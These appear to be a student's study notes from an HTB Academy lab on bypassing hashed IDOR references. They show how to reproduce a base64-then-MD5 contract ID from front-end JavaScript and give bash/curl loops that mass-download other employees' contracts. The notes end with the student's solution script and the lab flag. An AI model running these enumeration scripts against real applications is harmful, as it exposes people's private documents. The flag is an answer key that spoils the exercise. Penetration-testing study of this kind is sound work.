# Bypassing Encoded References

> **Module:** Web Attacks (HTB Academy, CPTS path)
> **Section:** Bypassing Encoded References
> **Status:** Read ✅ | Labs / practice: ⬜

---

## 1. Overview

- Previous section used **cleartext uids** — easy to enumerate.
- Some apps **hash or encode** object references to make enumeration harder — but it's **still often breakable**.
- This section: Employee Manager app, **Contracts** functionality.

---

## 2. Identify — The Hashed Reference

- Clicking `Employment_contract.pdf` triggers a **POST** to `download.php`:

```
contract=cdd96d3cc73d1dbdaffa03cc6cd7339b
```

- Using a `download.php` script (instead of direct file links) is a common pattern to avoid direct-linking issues — **but it's not inherently safe**.
- The `contract` value looks like an **MD5 hash** (one-way function — can't be decoded directly).

### 2.1 Attempting to Guess the Hashed Value

- Try hashing likely candidate values (uid, username, filename, etc.) and compare to the captured hash.

```bash
echo -n 1 | md5sum
# c4ca4238a0b923820dcc509a6f75849b -
```

- **No match.** Trying `uid` directly doesn't work.
- Could use **Burp Comparer** + fuzzing to test many candidate values against the target hash.
- If no match is found this way, it initially looks like a properly built **Secure Direct Object Reference** (unpredictable hash). But — check the front-end code first.

---

## 3. Function Disclosure — The Real Flaw

- Many apps (Angular/React/Vue, etc.) make the mistake of doing **sensitive calculations on the front-end**, exposing the exact logic.
- The download link calls: `javascript:downloadContract('1')`

### 3.1 The Vulnerable JS Function

```javascript
function downloadContract(uid) {
    $.redirect("/download.php", {
        contract: CryptoJS.MD5(btoa(uid)).toString(),
    }, "POST", "_self");
}
```

- Logic revealed:
  1. Take `uid` (e.g. `'1'`)
  2. **Base64-encode** it → `btoa(uid)`
  3. **MD5-hash** the base64 string → `CryptoJS.MD5(...)`
  4. Send as `contract` parameter

### 3.2 Reproducing It Manually

```bash
echo -n 1 | base64 -w 0 | md5sum
# cdd96d3cc73d1dbdaffa03cc6cd7339b -
```

> **Flags matter:** `echo -n` (no trailing newline) + `base64 -w 0` (no line wrapping) — otherwise the extra newline changes the final hash.

- **Match confirmed!** → The "secure-looking" hash is fully **reproducible** once the client-side logic is known.
- This converts what looked like a Secure Direct Object Reference back into an **exploitable IDOR**.

---

## 4. Mass Enumeration

### Step 1 — Precompute hashes for a range of UIDs

```bash
for i in {1..10}; do echo -n $i | base64 -w 0 | md5sum | tr -d ' -'; done
```

- `tr -d ' -'` strips the trailing space/dash that `md5sum` outputs, leaving a clean hash.

### Step 2 — Script to download all contracts

```bash
#!/bin/bash

for i in {1..10}; do
    for hash in $(echo -n $i | base64 -w 0 | md5sum | tr -d ' -'); do
        curl -sOJ -X POST -d "contract=$hash" http://SERVER_IP:PORT/download.php
    done
done
```

- `curl -sOJ` → silent, saves with server-provided filename (`-J` uses `Content-Disposition`), `-O` saves to disk.
- Result: downloads `contract_<hash>.pdf` for every UID 1–10 — **full mass enumeration of a "hashed" IDOR**.

---

## 5. Key Takeaways

- **Hashing/encoding a reference is not the same as access control.** If the hashing logic and inputs are **learnable** (especially from front-end JS), the hash is fully reproducible.
- Always check **client-side source code** for sensitive logic (hashing, encoding, signing) before concluding a reference is "secure."
- Watch for **chained transforms** (encode → hash, or hash → encode) — you need to replicate the **exact same sequence** (and exact input, e.g. string `'1'` not integer `1`) to reproduce the value.
- Shell gotchas worth remembering: `echo -n` and `base64 -w 0` to avoid newline/line-wrap artifacts that silently break hash matching.
- Once the "secure" reference is reversible, the exploitation path is **identical to plain IDOR** — just precompute values instead of using the raw ID.

---

## 6. Methodology Checklist (reusable)

1. Capture the download/action request and note the reference value's **format** (looks random/hashed vs. plain).
2. Try common candidate inputs (uid, filename, username) hashed directly — rule out the simple case.
3. **Inspect front-end JS** for the function generating that request — look for `md5`, `sha`, `btoa`, `encode`, etc.
4. Reconstruct the **exact transform chain** (e.g. `base64 → md5`) and test it against a known value.
5. If it matches, build a loop to **precompute values for a range of IDs** and automate requests (curl/wget, or Burp Intruder with a custom payload processing rule).
6. Document the transform chain for the report ("Insecure Direct Object Reference via reproducible client-side hashing").

---

## 7. Things to Revisit / Work On

- [ ] Practice this exact chain (`base64 -w 0` → `md5sum` → `tr -d`) against the HTB Contracts exercise
- [ ] Get comfortable reading minified/obfuscated front-end JS to spot hashing/encoding calls
- [ ] Learn Burp Intruder's **payload processing rules** (Hash, Base64 encode) to replicate this without a bash script
- [ ] Review common hash lengths/char sets (MD5 = 32 hex chars) to recognize hash types on sight
- [ ] Compare this section's approach to the plain-uid IDOR from the previous section — note what changed and what didn't
- [ ] Next section: likely IDOR privilege escalation or IDOR prevention
- [ ] Skills assessment for IDOR

---

## 8. My Notes

<!-- Add your own commands, JS snippets, and lab findings below -->

Question 1

Question 1
Try to download the contracts of the first 20 employee, one of which should contain the flag, which you can read with 'cat'. You can either calculate the 'contract' parameter value, or calculate the '.pdf' file name directly.

### At the developer tools, in the debug in the file contracts.php. i saw this content:

function downloadContract(uid) {
      window.location = `/download.php?contract=${encodeURIComponent(btoa(uid))}`;
    }

### so i used this bash script against it, saved in idor.sh

#!/bin/bash

url="http://SERVER_IP:PORT"

for i in {1..10}; do
    # Base64 encode the uid, then URL-encode it (jq handles URL-encoding safely)
    b64=$(echo -n "$i" | base64 -w 0)
    encoded=$(python3 -c "import urllib.parse,sys; print(urllib.parse.quote(sys.argv[1]))" "$b64")

    curl -sOJ "$url/download.php?contract=$encoded"
done

> ./idor.sh
> ls -la
> cat contract_98f13708210194c475687be6106a3b84.pdf
answer : HTB{h45h1n6_1d5_w0n7_570p_m3}